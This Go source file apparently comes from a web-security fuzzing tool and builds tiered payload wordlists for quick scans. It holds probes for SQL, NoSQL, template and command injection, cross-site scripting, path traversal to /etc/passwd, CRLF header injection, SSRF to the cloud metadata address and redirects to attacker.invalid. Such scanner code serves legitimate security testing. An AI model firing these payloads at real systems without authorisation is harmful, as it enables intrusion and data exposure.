package intruder

import "strings"

// Quick-test tiers are derived dynamically from the curated catalog so they
// stay in sync when a list grows and the first requests already cover every
// vulnerability class (round-robin interleave across sources, pinpoint probes
// first).
//
// Invariants the tiers keep: quick < standard < full (each a superset of the
// previous), no unresolved {{PLACEHOLDER}} payloads, no duplicates. Time and
// out-of-band sources appear only in the full tier.
const (
	QuickTestQuick    = "quick_test_quick"
	QuickTestStandard = "quick_test_standard"
	QuickTestFull     = "quick_test_full"
)

// pinpointProbes are the highest-signal detection payloads, one or two per
// class. They lead every tier so a quick run surfaces a hit within the first
// requests instead of after a long homogeneous block.
var pinpointProbes = []string{
	`'`,
	`"`,
	`' OR '1'='1`,
	`' OR 1=1-- -`,
	`1 AND 1=1`,
	`1 AND 1=2`,
	`' AND 1=1-- -`,
	`' UNION SELECT NULL-- -`,
	`<script>alert(1)</script>`,
	`<img src=x onerror=alert(1)>`,
	`<svg onload=alert(1)>`,
	`"><script>alert(1)</script>`,
	`'"><svg onload=alert(1)>`,
	`javascript:alert(1)`,
	`{{7*7}}`,
	`${7*7}`,
	`#{7*7}`,
	`<%= 7*7 %>`,
	`{{constructor.constructor('alert(1)')()}}`,
	`../../../../etc/passwd`,
	`....//....//....//....//etc/passwd`,
	`..%2f..%2f..%2f..%2fetc%2fpasswd`,
	`/etc/passwd`,
	`C:\Windows\win.ini`,
	`; id`,
	`| id`,
	`$(id)`,
	"`id`",
	`; whoami`,
	`*`,
	`*)(objectClass=*`,
	`admin*`,
	`' OR '1'='1' -- `,
	`{"$gt":""}`,
	`{"$ne":null}`,
	`{"$regex":".*"}`,
	`{"$where":"1==1"}`,
	`%00`,
	`..%00/etc/passwd`,
	`%0d%0aSet-Cookie: test=1`,
	`http://127.0.0.1/`,
	`http://169.254.169.254/latest/meta-data/`,
	`//attacker.invalid/`,
	`https://attacker.invalid/`,
	`a@b.invalid%0d%0aBcc:attacker@attacker.invalid`,
	`<svg><script>alert(1)</script></svg>`,
	`</script><script>alert(1)</script>`,
	`';alert(1)//`,
	`123456789012345678901234567890`,
	`AAAAAAAAAA`,
	`null`,
	`true`,
	`false`,
	`-1`,
	`0`,
	`999999999999999999999`,
	`[]`,
	`{}`,
	`{"__proto__":{"admin":true}}`,
	`{"a":1,"a":2}`,
	`[1,2,3`,
	`{"x":}`,
	`aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa`,
}

// quickSources is the ordered source list interleaved by the tier builder.
// Order is the class coverage order for the interleave; aggressive sources
// (last block) are only merged into the full tier.
var quickSources = []string{
	"sqli_error_based",
	"sqli_auth_bypass",
	"sqli_boolean",
	"sqli_union",
	"sqli_polyglots",
	"xss_basic",
	"xss_polyglots",
	"xss_event_handlers",
	"xss_attribute_context",
	"xss_js_context",
	"ssti_detection",
	"ssti_polyglots",
	"path_traversal",
	"lfi_linux_files",
	"lfi_windows_files",
	"cmd_injection",
	"cmd_injection_windows",
	"ldap_injection",
	"xpath_injection",
	"nosql_auth_bypass",
	"nosql_operators",
	"nosqli_payloads",
	"encoding_bypass",
	"unicode_bypass",
	"null_byte_variants",
	"open_redirect_bypasses",
	"host_header_injection",
	"crlf_header_injection",
	"json_fuzz",
	"jwt_payloads",
	"type_juggling",
	"prototype_pollution",
	"mass_assignment_values",
	"file_upload_bypass",
	"ssrf_bypass",
	"xss_dom",
	"xss_mxss",
	"xss_vue",
	"xss_angularjs",
}

var quickAggressiveSources = []string{
	"sqli_time_based",
	"sqli_stacked",
	"cmd_injection_blind",
	"xxe_payloads",
	"log4shell_payloads",
	"sqli_oob",
	"request_smuggling_payloads",
}

// QuickTestTier describes one derived pool: pinpoint probes plus
// perSource interleave depth over the curated sources.
type QuickTestTier struct {
	ID          string
	PerSource   int
	IncludeAggr bool
}

var quickTiers = map[string]QuickTestTier{
	QuickTestQuick:    {ID: QuickTestQuick, PerSource: 1},
	QuickTestStandard: {ID: QuickTestStandard, PerSource: 6},
	QuickTestFull:     {ID: QuickTestFull, PerSource: 30, IncludeAggr: true},
}

// hasRuntimePlaceholder reports whether p carries an unresolved runtime
// token such as {{OAST}} or {{ATTACKER_HOST}}. SSTI payloads also use {{...}},
// so a bare substring check would wrongly drop {{7*7}}; runtime tokens are
// all-uppercase identifiers, which template expressions are not.
func hasRuntimePlaceholder(p string) bool {
	for {
		i := strings.Index(p, "{{")
		if i < 0 {
			return false
		}
		p = p[i+2:]
		j := strings.Index(p, "}}")
		if j < 0 {
			return false
		}
		tok := p[:j]
		if tok != "" && tok[0] >= 'A' && tok[0] <= 'Z' {
			ok := true
			for k := 0; k < len(tok); k++ {
				c := tok[k]
				if !(c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || c == '_') {
					ok = false
					break
				}
			}
			if ok {
				return true
			}
		}
		p = p[j+2:]
	}
}

// buildQuickTestWordlists derives the three tier pools from the assembled
// preset map. Called from init after the curated and generated merges and
// before the global dedupe, so pools inherit dedupe for free.
func buildQuickTestWordlists(lists map[string][]string) map[string][]string {
	out := make(map[string][]string, len(quickTiers))
	for id, tier := range quickTiers {
		out[id] = buildQuickTestPool(lists, tier)
	}
	return out
}

func buildQuickTestPool(lists map[string][]string, tier QuickTestTier) []string {
	seen := make(map[string]struct{})
	var out []string
	add := func(p string) {
		if p == "" || hasRuntimePlaceholder(p) {
			return
		}
		if _, dup := seen[p]; dup {
			return
		}
		seen[p] = struct{}{}
		out = append(out, p)
	}
	for _, p := range pinpointProbes {
		add(p)
	}
	sources := quickSources
	if tier.IncludeAggr {
		sources = append(append([]string{}, quickSources...), quickAggressiveSources...)
	}
	for depth := 0; depth < tier.PerSource; depth++ {
		for _, id := range sources {
			list := lists[id]
			if depth < len(list) {
				// Depth is a position, not a payload count: placeholder
				// entries are skipped by add and simply consume a slot,
				// which keeps tiers strict supersets of each other.
				add(list[depth])
			}
		}
	}
	return out
}
